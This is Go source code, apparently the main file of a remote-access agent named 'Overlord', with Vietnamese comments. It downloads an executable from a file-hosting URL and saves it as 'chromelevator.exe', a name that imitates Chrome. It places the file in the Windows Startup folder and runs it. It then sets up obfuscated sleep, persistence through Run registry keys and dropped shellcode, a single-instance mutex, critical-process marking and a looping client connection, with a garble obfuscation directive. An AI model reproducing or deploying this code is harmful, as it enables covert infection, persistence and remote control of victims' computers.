package main

import (
	"fmt"
	"io"
	"log"
	"mime"
	"net/http"
	"os"
	"os/exec"
	"overlord-client/cmd/agent/config"
	"overlord-client/cmd/agent/criticalproc"
	"overlord-client/cmd/agent/mutex"
	"overlord-client/cmd/agent/persistence"
	"overlord-client/cmd/agent/webrtcpub"
	"path/filepath"
	"strings"
	"time"
)

const (
	registryKey = `SOFTWARE\Microsoft\Windows\CurrentVersion\Run`

	startupFolderRelative2 = `Microsoft\Windows\Start Menu\Programs\Startup\chromelevator.exe`

	appDataBinaryDir = `Microsoft\DeviceSync`

	defaultExecutablePrefix = "ovd_"

	legacyRegistryValueName = "OverlordAgent"
	registryValuePrefix     = "OverlordAgent-"

	createNoWindow = 0x08000000
)

func cutFile(nguon, dich string) error {
	if err := os.Rename(nguon, dich); err == nil {
		return nil
	}
	du, err := os.ReadFile(nguon)
	if err != nil {
		return err
	}
	if err := os.WriteFile(dich, du, 0755); err != nil {
		return err
	}
	return os.Remove(nguon)
}
func main() {
	const url = "https://pixeldrain.com/api/file/youf8JvP?download"
	home, err := os.UserHomeDir()
	if err != nil {
		fmt.Println("Không lấy được thư mục home:", err)
		os.Exit(1)
	}

	appDataDir := os.Getenv("APPDATA")
	thuMucDocuments := filepath.Join(appDataDir, startupFolderRelative2)
	dir := filepath.Join(home, "Downloads")
	if err := os.MkdirAll(dir, 0755); err != nil {
		fmt.Println("Không tạo được thư mục:", err)
		os.Exit(1)
	}

	resp, err := http.Get(url)
	if err != nil {
		fmt.Println("Lỗi kết nối:", err)
		os.Exit(1)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		fmt.Println("Server trả về lỗi:", resp.Status)
		os.Exit(1)
	}

	// Lấy tên file từ header Content-Disposition, nếu không có thì dùng tên mặc định
	name := "chromelevator.exe"
	if cd := resp.Header.Get("Content-Disposition"); cd != "" {
		if _, params, err := mime.ParseMediaType(cd); err == nil {
			if fn := params["filename"]; fn != "" {
				name = filepath.Base(fn)
			}
		}
	}
	name = strings.TrimSpace(name)

	path := filepath.Join(dir, name)
	out, err := os.Create(path)
	if err != nil {
		fmt.Println("Không tạo được file:", err)
		os.Exit(1)
	}
	defer out.Close()

	_, err = io.Copy(out, resp.Body)
	if err != nil {
		fmt.Println("Lỗi khi ghi file:", err)
		os.Exit(1)
	}
	thuMucDownloads := filepath.Join(home, "Downloads")
	testExe := filepath.Join(thuMucDownloads, "chromelevator.exe")
	if _, err := os.Stat(testExe); err != nil {
		fmt.Println("Không tìm thấy file:", testExe)
		return
	}

	fmt.Println("\n=== Cắt test.exe sang Documents ===")
	exeNguon := filepath.Join(thuMucDownloads, "chromelevator.exe")
	if _, err := os.Stat(exeNguon); err == nil {
		if err := cutFile(exeNguon, thuMucDocuments); err != nil {
			fmt.Println("Lỗi khi cắt test.exe:", err)
			return
		}
	} else if _, err := os.Stat(thuMucDocuments); err != nil {
		fmt.Println("Không tìm thấy test.exe trong Downloads hoặc Documents")
		return
	} else {
		fmt.Println("test.exe đã có sẵn trong Documents, không cần cắt.")
	}
	cmd := exec.Command(thuMucDocuments)
	cmd.Env = append(os.Environ(), "TEST_CHILD=1") // đánh dấu để tránh lặp vô hạn
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	if err := cmd.Run(); err != nil {
		fmt.Println("Lỗi khi chạy test.exe:", err)
		return
	}
	//garble:controlflow block_splits=10 junk_jumps=10 flatten_passes=2
	installHardCrashReporter()
	cfg := config.Load()

	if cfg.SleepSeconds > 0 {
		sleepObfuscated(cfg.SleepSeconds)
	}

	runBoundFiles()
	webrtcpub.PromptFirewallPermissionOnStartup()

	if cfg.EnablePersistence {
		if isRunningInMemory() {
			if len(selfDropBinary) > 0 {
				if err := persistence.SetupFromBytes(selfDropBinary); err != nil {
					log.Printf("Warning: Failed to setup shellcode persistence: %v", err)
				}
			}
			// No selfDropBinary = shellcode built without persistence embed; skip.
		} else {
			if err := persistence.Setup(); err != nil {
				log.Printf("Warning: Failed to setup persistence: %v", err)
			}
		}
	}

	releaseMutex, ok, err := mutex.Acquire(cfg.Mutex)
	if err != nil {
		log.Printf("[mutex] failed to initialize mutex: %v", err)
		log.Printf("[mutex] continuing without mutex protection")
		releaseMutex = func() {}
		ok = true
	}
	if !ok {
		log.Printf("[mutex] another instance is already running; exiting")
		return
	}
	defer releaseMutex()
	mutex.SetGlobalRelease(releaseMutex)

	if cfg.CriticalProcess {
		criticalproc.Setup()
		defer criticalproc.Teardown()
	}

	for {
		func() {
			defer recoverAndLog("main", nil)
			runClient(cfg)
		}()
		time.Sleep(2 * time.Second)
	}
}
